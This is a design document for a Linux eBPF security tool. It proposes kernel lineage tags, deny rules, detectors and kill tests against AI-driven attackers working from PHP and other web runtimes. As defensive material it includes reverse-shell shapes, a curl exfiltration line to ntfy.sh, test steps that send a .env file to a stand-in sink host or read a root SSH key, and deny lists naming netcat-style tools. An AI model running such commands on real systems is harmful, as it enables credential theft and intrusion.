# Design: web-runtime lineage (WEB_RUNTIME / WEB_SPAWN) against AI-driven post-exploitation

Reader: the repo owner. Doc type: design, no implementation. Out of scope: the HTTP-side and identity half of these intrusions (WAF, auth, API abuse, ARTEX), containerised web apps, Windows, and any change to the dogfood server during its audit week.

> **Owner decisions (2026-12-04):** a server web profile is in v1 scope. Build the recommended first slice, audit only. Soak it on a test PHP site on the dogfood server after its audit week. Auto-kill is off by default, as proposed. Later the same day:
> - **Q3, deploys:** required. Deploy hooks (git pull, composer, cache clears) run outside the web server's process tree, from a systemd unit or CI.
> - **Q4, `web_session`:** deferred. Decide when slice 2 is planned.
> - **Q6, orphan trigger:** the change covers web servers only (`WEB_RUNTIME` alone does not trigger). A process holding only `PKG_MANAGER` still becomes ORPHAN_OF when reparented, pinned by a test.
> - **Q7, containers:** out of v1.
>
> Every question in section 8 is answered except Q4, which is due at slice 2.
>
> **Q4 accepted (owner, 2026-12-09); built in slice 4.** `web_session` is in `TaskLineage` (`RAW_VERSION` 3) and `SessionMark._pad` is `tag_filter` (carried, 0 = every member, not read until slice 7). One deviation from §7 item 4: `WEB_UNITS` is keyed on (executable inode, unit leaf), not the unit alone. Keyed on the unit, every exec inside it would be a runtime and a shell the server runs would never be `WEB_SPAWN`. The leaf is read first and the parent walk runs only on a hit, with `parent_allow`'s `user.slice` and depth refusals.
>
> **Slice 5 built (2026-12-09), all audit (owner ruling D1).** S1: `file_open` sees an exec open by `__FMODE_EXEC` on all five legs; it is the `file_exec` hook bit. `exec.web-deny` and `web.staged` ship. S2: the name-suffix predicate is in the kernel (suffix rows in `NAMED`, one shared set of 15; `docs/spikes/verifier-counts.md`). `web.docroot` and `web.uploads` ship. K-W2's deny half (`web_exec_deny`) and K-W3 (`web_docroot`) pass on debian12 and alma9, their deny halves with test policies only. Deviations from the slice plan: no rule-level `hooks` (a `.runtime` rule takes every hook of its class), no `[web] uploads` key (four fixed upload trees under each root), suffixes stored in `NAMED` rather than new maps. Not built: the ELF/`#!` content filter.

Labels: **[V]** verified in code on `origin/main` at `1d30621` (file:line given). **[I]** inferred from verified facts or general knowledge, not checked here. **[U]** unverified; each one is a spike or a kill test below. Report claims are marked **[stated]** when the vendor post says the attacker did it, and **[hunting]** when it only appears in the vendor's detection queries.

## 1. Intent and threat

Two 2026 vendor reports describe AI-driven operators who get code execution in a web application and then work from the web runtime's process tree:

- **Microsoft, 2026-12-01, "Threat actors use AI-assisted framework to target Linux systems"** (CyberStrikeAI, later a modified ARTEX build called "Hounded"), https://www.microsoft.com/en-us/security/blog/2026/12/01/threat-actors-use-ai-assisted-framework-to-target-linux-systems-cyberstrike/
  - [stated] Entry through "a custom PHP application" at an ISP. Across the post's eight intrusions, shells were spawned by PHP-FPM, PHP-CGI, WebLogic, Talend and Next.js.
  - [stated] Commands ran as labelled batches, with `echo` marker lines (`===`, `###`, `---`) between the commands. The first batches covered host context, account, kernel, PHP restrictions and application files. Privilege-escalation probes covered sudo, pkexec, SUID and sudoedit.
  - [stated] The operator read app configuration, credential-decoding routines and database settings, and `/etc/passwd` and `/etc/shadow`. It then "called the application's own database helper with recovered credentials" against a database on another host, about seven minutes after the first recovered command.
  - [stated] It "uploaded PHP shells to three peer servers" through a peer's upload handler "within 13 minutes". It staged and launched native executables on peers. When direct connections failed, it configured a peer as an internal relay and "pointed native payloads at local listeners".
  - [stated] Persistence: `authorized_keys` changes, crontab writes, `zz`-prefixed PHP implants, beacon scripts. Exfiltration: output returned in HTTP responses, and webhook posts (`curl --data-binary @<file>` to ntfy.sh).
  - [hunting] The named files (`.env`, `wp-config.php`, `db.inc`, `credentials.php`, `id_rsa`, `.netrc`, `SerializedSystemIni.dat`) and the read tools (`cat`, `grep`, `find`, `head`, `tar`) are from Microsoft's hunting queries. Their thresholds, "at least 20 distinct command lines per host in a one-minute window" and "at least five matching batches per host" in 15 minutes, are query thresholds, **not an observed rate**. The brief this doc answers quoted them as observed. They are not.
- **Unit 42, 2026-10-15, "AI-Powered Espionage Campaign Targets Government Linux Infrastructure"** (CL-UNK-1211), https://unit42.paloaltonetworks.com/ai-campaign-targets-linux-infrastructure/
  - [stated] PHP web shells. Persistence by setting `auto_prepend_file` "across all PHP configurations under the directories /etc/php/ and /opt/plesk/php/", pointing at a shell disguised as a system file under `/usr/lib/php/`.
  - [stated] `.bashrc` replaced with a copy that aliases `sudo` to a fake prompt and logs the password. The SysGoRAT Go RAT used WebSocket C2 and persisted through a systemd unit plus a copy in `/usr/local/bin/`, or a five-minute cron job. Reverse shells used mkfifo + netcat, `bash -i >& /dev/tcp`, Python and gs-netcat. LinPEAS, then PwnKit (CVE-2021-4034), then SUID copies of bash and python.
  - [stated] AI signs: "conversational, step-by-step reasoning notes" left in artifacts, heavy Base64, and switching between languages. **No timing figures.**
- **ARTEX** (Unit 42) is HTTP, identity and API abuse. It is out of scope. If it reaches code execution, it looks like the two above.

Research note 04 already names this class: row 10 (LOTL) lists "lineage-aware policy (a web worker must not spawn a shell)" as the layer that can stop it, and nothing ships it (`docs/research/04-threat-landscape.md:33`). Its gaps G1 (secret access by lineage) and G3 (persistence-write guard) are written for agents and installs. This design extends both to web lineages.

**Why trueroot sees none of this today:**
- Every policy rule needs a tag. The file-policy walk returns before any rule when the opener has no tags (`trueroot-ebpf/src/policy.rs:406`) [V]. `check` forbids rules with empty tags [V].
- No tag covers a web runtime (`trueroot-common/src/lib.rs:14-21`: AGENT=1 … PKG_MANAGER=16, ALL=31) [V].
- So php-fpm → `sh` → `cat .env` produces exec records with command lines and nothing else.

## 2. Goals, non-goals, anti-goals

**Goals**
- W1. Tag a web runtime and, separately, everything it execs, in the kernel at exec time, with the same inheritance rules as the existing tags.
- W2. Put the credential firewall (G3), persistence firewall (G4), egress (G8) and response (G9) behind those tags, audit first.
- W3. Detect the operator's command shape (marker batches, bursts) per runtime.
- W4. A replay VM scenario that walks the reported chain and is the kill test for every proposal.

**Non-goals**
- Blocking the initial RCE. That is the app's or a WAF's job.
- Containers (docker or k8s web apps). Their exe inodes are on overlayfs and their unit names are not stable (spec §4 non-goal: no Kubernetes focus).
- PHP code running inside the runtime (`file_get_contents`, `include`). The runtime's own reads look like the app. Only foreign credentials are guarded against it (§5.7).
- Mail, FTP and other daemons.

**Anti-goals (a failure even if it "works")**
- An outage: a deny or a kill that stops the web server itself, or breaks `mail()`, uploads, or WordPress self-updates without the operator choosing it.
- Killing php-fpm or apache as "the lineage". The runtime is the victim, not the payload.
- A tag that relaxes anything. WEB tags only restrict, like AGENT.
- Claims that egress control stops exfiltration in general. Web shells return output in the HTTP response (Microsoft, [stated]), which is inbound traffic.

## 3. Constraints (verified at `1d30621`)

- **Tag bits.** `tags` is a `u32` with five bits used (`lib.rs:14-21`) [V]. Two more bits cost no layout change. `TaskLineage` holds `tags, orphan_of, child_tags, parent_tgid_at_fork, agent_session, pkg_session` (`lib.rs:420-429`) [V]. A third session is a layout change: `tests/layout.rs`, `RAW_VERSION` (`lib.rs:394`), and the mirror map's value size.
- **Inheritance as built.**
  - At fork the child gets `tags = parent.tags | parent.child_tags` (`trueroot-ebpf/src/fork.rs:52`) [V].
  - At exec tags are only added, from catalogue hits' `self_tags`, and `child_tags` is replaced when a hit has a nonzero id (`exec.rs:338-345`) [V]. Nothing ever removes a tag [V].
  - **Consequence:** a catalogue `child_tags = WEB_…` on php-fpm would also tag its *forked workers*. php-fpm workers fork and never exec, so `child_tags` cannot separate "the runtime" from "what the runtime execs" (§5.1).
- **Orphan rule.** `orphan_check` sets `ORPHAN_OF` on *any* tagged process whose parent changed (`lineage.rs:100-117`) [V]. `ORPHAN_TRACKED` (what `orphan_of` remembers) is AGENT | PKG_INSTALL | AGENT_UNSAFE_LAUNCH (`lineage.rs:24`) [V]. A daemon that double-forks (apache2 and nginx under `Type=forking` [I]) would become `ORPHAN_OF`. Every `.install` rule names `ORPHAN_OF` (`assets/policy.toml`, e.g. `cred.system.install`) [V], so a tagged web server would fall under all of them.
- **Decision semantics differ by module.**
  - File policy: first enforce-mode deny, else first deny, else allow. **Deny wins** (`policy.rs:18-21`) [V].
  - Egress: every rule whose `tag_mask` hits applies, and the allowed sets are the **union** (`egress.rs:56-60`) [V]. A process holding two web tags gets both tags' destinations.
  - FIM auto-accept needs **exactly** `PKG_MANAGER`, so any other tag wins (`fim/judge.rs:41`) [V].
- **Catalogue.**
  - The default `search_paths` has no `/usr/sbin` (`assets/catalogue.toml:21-30`) [V]. Debian's `php-fpm8.x`, `apache2` and `nginx` live there [I].
  - Catalogue files may set only AGENT, PKG_INSTALL and PKG_MANAGER (`catalogue.rs:85-101`) [V].
  - `TRUST_TAGS = PKG_MANAGER` (`catalogue.rs:55`) [V]: only that tag needs root-controlled paths, so a restricting tag may match by `basename`.
- **Homes.** `~/` expands to uid ≥ 1000 plus `/root` (`trueroot-policy/src/compile.rs:117-135`) [V]. `www-data` (uid 33, home `/var/www`) is not a home, so its `~/.ssh/authorized_keys`, `~/.netrc` and history are in no class and no FIM set.
- **Detection.**
  - The real engine rejects aggregation: the `aggregation_is_unsupported` test runs `SigmaEval` (`detect/engine.rs:212-218`) [V].
  - The view answers five fields, with no lineage field (`detect/view.rs:13-19`) [V]. argv is cut at 512 bytes [V].
  - Detection never triggers a response: there is no call into `response` from `detect/` [V].
- **AV.** `av_watch_dirs` defaults to `~/Downloads`, `/tmp`, `/dev/shm` and is a *sweep* list (`config.rs:203`, `av/sweep.rs`) [V]. In-kernel strict mode (W2 slice 3) and the known-bad deny (slice 2) are **not built**. No AV program is in `trueroot-ebpf/src/main.rs`, and `av_strict` is only reported in status (`status.rs:398`) [V].
- **Egress.** The daemon never calls `compile_egress`, so egress rules reach the kernel only from the test harness (`limitations.md`, "Egress rules reach the kernel only through the test harness") [V by grep].
- **Response.** `RESP_SESSIONS` is declared (`trueroot-ebpf/src/maps.rs:204`) but no eBPF program reads it, and the daemon does not wire `response` beyond the module (`lib.rs:29`) [V]. Kill-lineage targets a `SessionRef` (W5 design §Kill-lineage).
- **Verifier.** `sched_process_exec` verifies 124k–197k instructions of 1M (`docs/spikes/verifier-counts.md`, W1 Task 10 table) [V]. The file programs are the tight ones (debian12 `file_open` 430k), and §5.1 adds nothing to them.
- **Policy limits.** At most 8 rules per class (`lib.rs:396`), one class per inode, and at most 8 absent named files per class [V via the linPEAS design §3].
- **Dogfood server.** A read-only inventory on 2026-12-04 found no web runtime and only sshd listening. Nothing there can soak these rules yet.

## 4. Approaches considered

| | Approach | Trade-off | Verdict |
|---|---|---|---|
| A | Sigma rules only: `ParentImage` ends with php-fpm/httpd/java/node | No kernel change. Detection only. ParentImage is absent for parents older than the daemon (`limitations.md`, "Parent fields can be absent"). No prevention, no egress, no grandchildren | Keep as the fallback below T2. Not the design |
| B | One tag, WEB_RUNTIME, on the runtime and all its descendants | Simple. But the runtime reads its own `wp-config.php`, so app-config rules cannot use it, and kill targets the server | Rejected |
| **C** | **Two tags: WEB_RUNTIME (catalogued, on the server and its forked workers) and WEB_SPAWN (added at any exec under WEB_RUNTIME that is not itself a runtime); a `web_session` for response** | Separates "the app" from "what the app ran". One small exec-time rule. A contract change for the session | **Chosen** |
| D | Tag by listening-socket owner (`socket_listen`) | Finds unknown runtimes, but tags late (after `listen`, workers forked earlier are missed). T2-only hook. Over-tags dev servers | Rejected as identity. Kept as a discovery aid (`web discover`, §5.1) |

## 5. Design: proposals 1–6

### 5.1 Proposal 1, the tags: **accepted, modified to two bits**

**Bits.** `WEB_RUNTIME = 32`, `WEB_SPAWN = 64`, `ALL = 127`. No struct change for the bits.

**WEB_RUNTIME, how a process gets it.**
- **Exe (dev, ino) catalogue** for native servers: `php-fpm*`, `php-cgi*`, `apache2`, `httpd`, `nginx`, `lighttpd`, `uwsgi`, `unitd`.
  - Add `/usr/sbin` to `search_paths`.
  - Versioned names (`php-fpm8.2`) need either an explicit list or `basename` matching. `basename` is acceptable here because the tag only restricts (§3, TRUST_TAGS).
  - **Not** the `php` CLI: cron-run PHP stays untagged. That is the main burst false-positive source avoided (§5.5).
- **Systemd unit** for interpreter-hosted apps (java/Tomcat/WebLogic, node/Next.js, gunicorn). Tagging every `java` or `node` would tag a developer's desktop.
  - New catalogue field `units = ["tomcat10.service", "myapp.service"]`, compiled to a `WEB_UNITS` hash map keyed like `LAUNCH_UNITS` (`UnitKey`, `lib.rs:480-486`).
  - At `sched_process_exec`, one read of the exec'ing task's cgroup leaf name and one lookup. It uses the `ancestry.rs` cgroup-name reader (`ancestry.rs:97-160`) but not its 8-level walk.
  - Same refusals as `parent_allow`: any `user.slice` path never matches (`limitations.md`, "`parent_allow` by unit").
- **Listening-socket owner:** not an identity. `trueroot web discover` (read-only) lists listeners and their exe and unit from `/proc`, and prints catalogue lines to paste. The owner's own inventory step, made repeatable.

**WEB_SPAWN, how a process gets it.** In exec phase 6, after `added` is computed (`exec.rs:340`):

```
if l.tags & WEB_RUNTIME != 0 && v.self_tags & WEB_RUNTIME == 0 { l.tags |= WEB_SPAWN; added |= WEB_SPAWN }
```

- So `php-fpm → sh` gets WEB_SPAWN, while php-fpm re-exec'ing itself on reload does not.
- Tags are only added, so a WEB_SPAWN tree that later execs `php-fpm` stays WEB_SPAWN.
- It is derived, not catalogue-settable, like ORPHAN_OF.

**Sessions.**
- New `web_session: SessionRef` in `TaskLineage`, set in phase 7 where AGENT and PKG_INSTALL set theirs (`exec.rs:371-379`), when WEB_RUNTIME is first added. Its root is the runtime master.
- Kill uses it with a tag filter (§5.6). The burst detector keys on it (§5.5). The DNS-grade session match in `egress.rs:233` and `net.rs:163` gains it.
- This is the one contract change: a layout bump and a `RAW_VERSION` bump.

**Orphan rule.**
- `orphan_check` must not fire on WEB_RUNTIME alone. Change the trigger from `l.tags != 0` to `l.tags & ORPHAN_TRIGGER != 0`, with `ORPHAN_TRIGGER = ALL & !(WEB_RUNTIME | PKG_MANAGER)`, so a double-forking server is not `ORPHAN_OF`.
- Add `WEB_SPAWN` to `ORPHAN_TRACKED`, so a payload detached with `nohup`/`setsid` (Microsoft's "detached agent", [stated]) becomes `ORPHAN_OF` with `orphan_of = WEB_SPAWN`. That is a good signal.
- Today a reparented PKG_MANAGER-only process also becomes ORPHAN_OF [V, `lineage.rs:110`]. This change fixes that too. Flag it in review as a behaviour change.

**Interaction with existing tags.** Union, as today.
- A web shell that runs `sudo apt install` keeps WEB_SPAWN through setuid (spec §5). dpkg's `PKG_MANAGER` then does not earn FIM auto-accept, because the tags are not exactly `PKG_MANAGER` (`judge.rs:41`) [V].
- File policy: deny wins [V].
- Egress: allow-union [V]. A WEB_SPAWN process also holds WEB_RUNTIME, so it reaches everything the runtime may reach. Making spawns stricter than their runtime needs an `except_tags` mask on `EgressRule`. That is deferred (§5.4).

**Seeding.** `seed.rs` must apply the WEB_SPAWN rule and the unit match, so a php-fpm and its shells started before the daemon get the same tags (`seed.rs:1-35` promises parity with `exec.rs`) [V]. A unit match on a running process reads `/proc/<pid>/cgroup`.

**Verifier.**
- The WEB_SPAWN rule is two bit tests.
- The unit lookup is one bounded kernfs name read (the name is already a `UnitKey` read in `ancestry.rs`) plus a hash lookup.
- Estimate under +5k verified instructions on `sched_process_exec`, against about 800k of headroom [I]. Measure it on all five legs and append it to `verifier-counts.md`.
- The file and inode programs gain nothing, because rule matching is `tag_mask & tags` (`policy.rs:304`) [V].

### 5.2 Proposal 2, shell and recon exec from web lineages: **accepted, modified to "audit all, deny a short class, never deny `sh`"**

- **Never deny `/bin/sh` for WEB_RUNTIME.**
  - PHP's `exec`/`system`/`shell_exec`/`passthru`/`popen` run `/bin/sh -c` [I, PHP manual].
  - `mail()` popens `sendmail_path` through the shell [I].
  - A shell deny breaks every site that sends mail.
- **Audit:** free once the bit exists. Every exec in a WEB_SPAWN tree is already an exec record, and the bit makes it selectable. Add a sixth Sigma view field, `Tags` (the event's tag names), so rules can say `Tags|contains: WEB_SPAWN`. This is userspace only (`detect/view.rs:13`).
- **Deny class `exec.web-deny`** (WEB_SPAWN, audit first): the tools the reports name for payload and lateral work, not for recon.
  - The default set: `nc`, `ncat`, `socat`, `telnet`, `curl`, `wget`, `ssh`, `scp`, `base64`, `xxd`, `pkexec`, `gcc`, `cc`, `python*`, `perl`, `gs-netcat`, `mkfifo`.
  - It needs a new rule hook bit `file_exec`: a `file_open` with `FMODE_EXEC`, the way `file_write` is a `file_open` with `FMODE_WRITE` (`policy.rs:17`) [V for the write pattern]. Without it the class would also deny *reading* those files.
  - That `security_file_open` runs for the exec open is [U]: spike S1.
- **Recon (`id`, `uname`, `sudo -n -l`, `find -perm`) stays audit.** Denying it buys little: the shell builtins can read files (`while read l; do echo "$l"; done < .env`). The credential firewall (§5.7) is the real control, and it sees the builtin's open.
- **Staged native executables:** exec from `/tmp`, `/dev/shm`, `/var/tmp` and the docroot by WEB_SPAWN. A `file_exec` rule on those directory classes, deny, audit first. **Known bypass:** `ld.so /tmp/x` is an open for read plus an mmap. It waits for W2's `mmap_file` program.
- **Allowlist:**
  - `sendmail`, `convert`/`magick`, `gs`, `ffmpeg`, `git`, `composer` are not in the deny class. They pass by default.
  - **Deploy hooks are a requirement on the operator, not an allowlist.** Run deploys outside the web lineage (a systemd path or socket unit, or a queue worker). A webhook-triggered `deploy.sh` under php-fpm is indistinguishable from an attacker and would trip §5.3, §5.5 and §5.7.
  - The kernel cannot remove a tag, so no allowlist entry can "untag" a subtree [V].
- **Marker batches** (coordinator input, Microsoft [stated]): one Sigma rule over a single exec, no aggregation.
  - Match: `Image` ends with `/sh`, `/dash` or `/bash`; `CommandLine` contains one of `echo ===`, `echo '==='`, `echo "==="`, `echo ###`, `echo ---`, and their quoted forms; `Tags` contains `WEB_SPAWN` (or `ParentImage` is a catalogued runtime, below T2).
  - Level `high`.
  - **False positives:** build and CI scripts print `=== step ===` all the time. The `WEB_SPAWN` condition is what makes this rule viable, and without it the rule should not ship.
  - The 512-byte argv cut does not hurt it, because the first marker is near the start.
  - Matching is case-sensitive, which is fine for punctuation.
- **The existing linPEAS pack** (`assets/sigma/linpeas/`: `sudo_list`, `suid_find`, `private_key_search`, `shadow_read_tool`, `known_tool`) already matches the stated sudo, SUID and shadow probes. It is parent-agnostic. Keep it; with `Tags` the alert says "from the web runtime", which is what raises its priority.

### 5.3 Proposal 3, docroot write guard: **accepted for WEB_SPAWN and config; modified for the runtime (needs a name predicate); "hold until scanned" rejected for PHP**

- **The AV cannot "hold until scanned" a `.php` file, even once strict mode is built.** A web shell is never exec'd: php-fpm *opens and interprets* it. W2's strict mode denies exec and executable mmap only (W2 design §Kernel side: "Strict denies exec-like use only") [V in doc].
  - The real control for a dropped web shell is spec Phase 3, trust handoff: deny an automatic consumer (php-fpm) opening a file written by a tagged lineage.
  - This is the strongest concrete case for Phase 3 so far. Record it there and do not reinvent it here.
- **Docroot classes**, configured per host (`[web] roots = ["/var/www/html"]`, upload dirs listed separately because of the depth limit: `DIR_WALK_DEPTH = 4` reaches a file whose parent is at most 3 levels below the root, `lib.rs:398-406` [V], so `wp-content/uploads/2026/12/` needs `uploads` as its own root):
  - `web.docroot.spawn`: WEB_SPAWN, `write` + `namespace`, deny, audit first. Nothing a web shell runs should create or change files in the docroot, once deploys run outside the lineage (§5.2).
  - `web.docroot.runtime`: WEB_RUNTIME, `namespace`, **audit only**. The runtime creates uploads, caches and (for WordPress) plugin and core updates, so a deny here breaks self-updates. The daemon filters the records by name and content (`.php`, `.phtml`, `.phar`, `.php[0-9]`, `.jsp`, `.jspx`, `.war`, `.htaccess`, `.user.ini`, ELF magic, `#!`) and alerts. Microsoft's upload-handler shells on peers had the runtime itself as the writer.
  - **Upload dirs, deny for the runtime too:** needs a kernel *name-suffix* predicate per class. Classes key on inodes and exact names today, with no extension match. Slice 5, behind a spike on its cost in `inode_create`/`inode_rename`, which are the tight programs on debian12.
  - `.user.ini` and `.htaccess` are in the set because php-fpm/CGI honour per-directory `.user.ini`, which is Unit 42's `auto_prepend_file` trick without touching `/etc` [I, PHP manual].
- **PHP config, `persist.php`** (new): `/etc/php/**`, `/opt/plesk/php/**`, `/usr/lib/php/` (Unit 42's shell location, [stated]), `write` + `namespace`.
  - Rules: AGENT, PKG_INSTALL, ORPHAN_OF, WEB_RUNTIME, WEB_SPAWN.
  - An attacker who reached root through PwnKit still carries WEB_SPAWN (tags survive setuid, spec §5), so this denies the Unit 42 edit **if** the root came from the web lineage.
  - An SSH-borne root is untagged. FIM is its only witness, so add `/etc/php` to a FIM set judged by `truth` (dpkg/rpm).
- **ELF and shebang payloads:** §5.2's exec rule, and W2 strict mode with the web upload dirs plus `/var/tmp` added to its locations when slice 3 lands.

### 5.4 Proposal 4, egress default: **accepted, audit and learning only, blocked on W4 Task 13a**

- **Rule:**
  - `web-runtime-egress`: WEB_RUNTIME → `[[dest_set]]`s for the DB (CIDR and port), named upstreams (payment, mail relay, update servers), and loopback.
  - WEB_SPAWN gets the same sets through the union (§3). That is a known widening, accepted for v1.
- **Learning:** `trueroot web learn --since 7d` reads `net_flow` rows and DNS learns for the WEB_RUNTIME exes and units, then prints a draft `dest_set` for the owner to edit. Never auto-applied: auto-learning would learn the attacker's first connection.
- **Limits that apply as written:**
  - DNS learning is host-wide under systemd-resolved (`limitations.md`, "Under systemd-resolved the grade is host-wide").
  - DoH is never learned.
  - Shared CDN addresses defeat name lists.
  - Enforcement waits for the daemon to write egress maps at all (W4 Task 13a) [V].
- **Would it have stopped what was reported?** Honestly:

| Reported step | Stopped? | Why |
|---|---|---|
| `curl --data-binary @` to ntfy.sh | **Yes, in enforce** | ntfy.sh is not in the runtime's sets. Needs DNS learning live and ntfy.sh not sharing an address with an allowed name [I] |
| Native executable downloads | **Yes, if fetched over HTTP(S) to the internet**; no if uploaded through the app | An upload is inbound. Microsoft does not say which [stated: "staged … launched shortly after related requests"] |
| Output returned in the HTTP response | **No** | Inbound, by design |
| DB helper with recovered creds to another host | **No** | The DB destination is allowed by definition |
| Peer upload-handler shells | **No** if the peers are an allowed upstream or the same app's peers; yes otherwise | Depends on the set |
| Internal relay ("pointed native payloads at local listeners") | **Likely no** | Loopback is in the set, and a listening relay is inbound. Microsoft's own advice is to alert on new listeners, which needs a `listen` hook trueroot does not have |

### 5.5 Proposal 5, burst rule: **accepted, in the detector thread, not Sigma**

- **Where:** a new stage in the detection thread, next to Sigma, over exec events. Sigma cannot express it (§3) [V].
- **Key:** `web_session` (the runtime master), **not** the spawn root. Each HTTP request's `sh -c` is a new spawn tree, so a per-spawn window would see one batch at a time [I from how `system()` works].
- **Rule:**
  - ≥ 20 distinct `CommandLine` hashes from WEB_SPAWN members of one `web_session` in 60 s, or ≥ 5 marker-batch matches in 15 min. Both are Microsoft's hunting thresholds [hunting], used as starting values.
  - Output: an `alert` with the session, count, first and last command line, and a 32-entry sample.
- **State:** per session a ring of (hash, ts), capped at 64 entries, for at most 1024 sessions. About 1 MiB worst case. Evicted when the session's root exits.
- **False positives:**
  - Cron-driven PHP runs through the `php` CLI, which is not catalogued, so it is untagged.
  - wp-cron triggered over HTTP runs inside php-fpm and spawns nothing unless a plugin shells out [I].
  - Deploys run outside the lineage (§5.2).
  - What remains are apps that shell out per request with varying arguments (`convert` with per-image paths). The distinct-hash count would climb. Normalise digits and paths in the hash (`/var/www/…/123.jpg` → `<path>`) before counting. To measure on a real site in audit, a week, before any response is wired to it.

### 5.6 Proposal 6, auto-response: **accepted as narrow, off by default, after W5's kernel programs exist**

- **Timeline:** Microsoft reports credential use about 7 minutes in and three peers at 13 [stated]. A human reading a Wazuh alert will not act inside that. Anything automatic must be in the daemon.
- **What may trigger an automatic kill.** Only with `response_enabled = true` plus a new `web_auto_kill = true`, both default false:
  1. A WEB_SPAWN credential-firewall match on a foreign credential (`cred.ssh`, `cred.system`, `.netrc`), **and** a burst or marker alert in the same `web_session` within 5 minutes. Two independent signals.
  2. A `known_tool` (linpeas, pspy, PwnKit names) or reverse-shell shape (`/dev/tcp/`, `mkfifo` + `nc`) under WEB_SPAWN.
  3. An AV known-bad verdict on a file a WEB_SPAWN tree wrote or exec'd (W2 slice 2).
- **What it kills:** the members of the `web_session` that hold WEB_SPAWN, never the runtime.
  - The kernel mark is per session (`RESP_SESSIONS`, `SessionMark` at `lib.rs:726-740`) [V]. It needs a tag filter so the doom applies to WEB_SPAWN members only.
  - `SessionMark._pad: u32` can carry it (0 = all members). That keeps the struct size.
  - The enumerator filters the same way.
- **Alert only:** everything else, including a single cred match, a single burst, and any `.web.runtime` record.
- **Never automatic:** host isolation (a production web server offline is the outage anti-goal) and freeze of the runtime.
- **Honest limit:** killing the spawn tree is whack-a-mole. The shell file stays, and the next request spawns again. The kill's value is buying time and cutting an in-flight batch. The durable controls are §5.3's write deny and §5.7's read deny. A kill should also schedule an AV scan of every file the session wrote: FIM capture already attributes writes to the session [V, `fim.rs` looks the writer's lineage up].

### 5.7 Credential firewall paths for servers

- **App config** (`web.appcfg`, new, `file_open` + `namespace`): resolved from `[web] roots`.
  - Paths: `.env`, `wp-config.php` (and one level up, which WordPress allows), `config/database.php`, `app/etc/env.php`, `sites/*/settings.php`, `configuration.php`, `db.inc`, `credentials.php`, `WEB-INF/classes/application*.properties`, `SerializedSystemIni.dat`.
  - Rule `web.appcfg.spawn`: WEB_SPAWN, deny, audit first.
  - **No WEB_RUNTIME rule.** The app includes its own config.
  - The 8-absent-names limit means each host lists only what exists. `trueroot web discover` prints it.
- **Foreign credentials:** add `.web` rules naming **both** WEB_RUNTIME and WEB_SPAWN to `cred.ssh`, `cred.system`, `cred.tokens`, `cred.dev-tokens` (`.netrc`) and `cred.history`. A PHP runtime has no reason to open another user's private key or `/etc/shadow`. This is the one place in-process PHP reads are guarded.
- **Service homes:** add the homes of the users running catalogued runtimes (`www-data` → `/var/www`, `nginx`, `apache`) to the `~/` expansion. Then `~/.ssh/authorized_keys`, `~/.netrc` and history apply there, and `persist.shell-rc` covers the Unit 42 `.bashrc` swap for that user.
  - Cost: NAMED slots per absent file per home. The shipped default fits 19 homes (`limitations.md`, G-26). Adding two or three service homes is fine; check it in `shipped_policy_fits_the_maps_with_many_homes`.
- **Persistence:** add WEB_RUNTIME and WEB_SPAWN to `persist.system` (`/var/spool/cron/**`, unit dirs), `persist.path` (`/usr/local/bin`, where SysGoRAT copies itself [stated]), `persist.privilege` and `persist.shell-rc`. The `crontab` binary runs under the spawn's tags, so its spool write matches.

## 6. Replay VM scenario: the kill test for each proposal

**Fixture: `lt-webd`.** A copy of the vmtest binary under a hidden `webd` mode, catalogued `tags = ["WEB_RUNTIME"]` in the test catalogue, the way `lt-agent` and `lt-npm` are (`trueroot-vmtest/src/scenarios/lineage.rs:85-164`) [V for the pattern]. It mimics php-fpm without any package:
- a master that listens on loopback and **forks** workers, which never exec;
- `--daemonize` double-forks, like apache;
- `GET /run?cmd=` → `sh -c` (PHP `system()`);
- `POST /upload?path=` → the worker writes the body;
- `GET /include?path=` → the worker opens and reads (PHP `include`);
- `GET /mail` → `sh -c '/usr/sbin/sendmail -t -i'` against a stub.

It runs on every leg with no network. A second, optional leg installs real `php-fpm` + a 20-line PHP endpoint on debian12 in a networked prepare step (as `bench` does for fedora, `bench/workloads/common.rs:84`), for fidelity, after the fixture legs pass.

Scenario `web_chain`, one assertion group per proposal. Each is written first and must fail for the intended reason before the code lands:

| Kill test | Steps | Pass when |
|---|---|---|
| K-W1 tags | Start `lt-webd`; `/run?cmd=id`; `--daemonize` variant; `/run?cmd=nohup sleep 60 &` | Master and workers carry WEB_RUNTIME, not WEB_SPAWN. `id` carries both. The daemonized master is **not** ORPHAN_OF. The detached `sleep` is ORPHAN_OF with `orphan_of ⊇ WEB_SPAWN`. The seeded case gives the same tags for a `lt-webd` started before the daemon |
| K-W2 exec | A marker batch `sh -c 'echo ===; id; echo ===; uname -a; echo ===; sudo -n -l; echo ===; find / -perm -4000 -maxdepth 1'`; `/run?cmd=curl …`; `/mail` | The marker rule and `sudo_list`/`suid_find` alerts carry `Tags` WEB_SPAWN. `curl` is a `policy_match` (`exec.web-deny`, audit), and denied in enforce. `sendmail` is not matched. The same batch from an untagged shell does not fire the marker rule |
| K-W3 docroot | `/upload` of `uploads/zz.php`; `/run?cmd=cp x /srv/www/zz.php`; `/run?cmd=sudo sh -c "echo auto_prepend_file=… > /etc/php/test/conf.d/zz.ini"`; `/upload` of `uploads/.user.ini` | Runtime upload: an alert naming the `.php` and `.user.ini`. Spawn copy: denied in enforce. The php.ini drop through sudo: denied in enforce (the tag survived setuid) |
| K-W4 egress | A loopback resolver fixture (as `net_egress` uses); `curl --data-binary @/srv/www/.env http://sink.test/`; the worker connects to `db.test:5432` | The sink is `would_deny` (reason `never_learned`), denied in enforce once 13a lands. The DB connect is allowed |
| K-W5 burst | 25 requests with distinct commands in 50 s; then 25 `convert`-style requests that differ only in a file name | One burst alert keyed on the runtime's `web_session` for the first. None for the second (normalisation) |
| K-W6 response | With `response_enabled` and `web_auto_kill`: `cat /root/.ssh/id_ed25519` (fixture key) plus a marker batch | The spawn members are dead within `kill_deadline_s`. The `lt-webd` master and worker pids are unchanged, and the next request is served |
| K-W7 creds | `/include?path=/srv/www/.env` (runtime); `/run?cmd=cat /srv/www/.env`; `/include?path=/root/.ssh/id_ed25519` | Runtime config read: no match. Spawn read: deny (audit, then enforce). The runtime's read of a foreign key: deny |

Spikes before code:
- **S1:** does `lsm/file_open` see the exec open with `FMODE_EXEC` on all five legs, and can the rule tell it apart? [U]
- **S2:** the verifier cost of the unit leaf lookup in `sched_process_exec`, and of a name-suffix predicate in `inode_create`/`inode_rename` on debian12.
- **S3:** which of apache2 and nginx on the legs actually reparent under systemd (`Type=forking`) [I]. This sizes the orphan change.

## 7. Recommended order and the smallest first slice

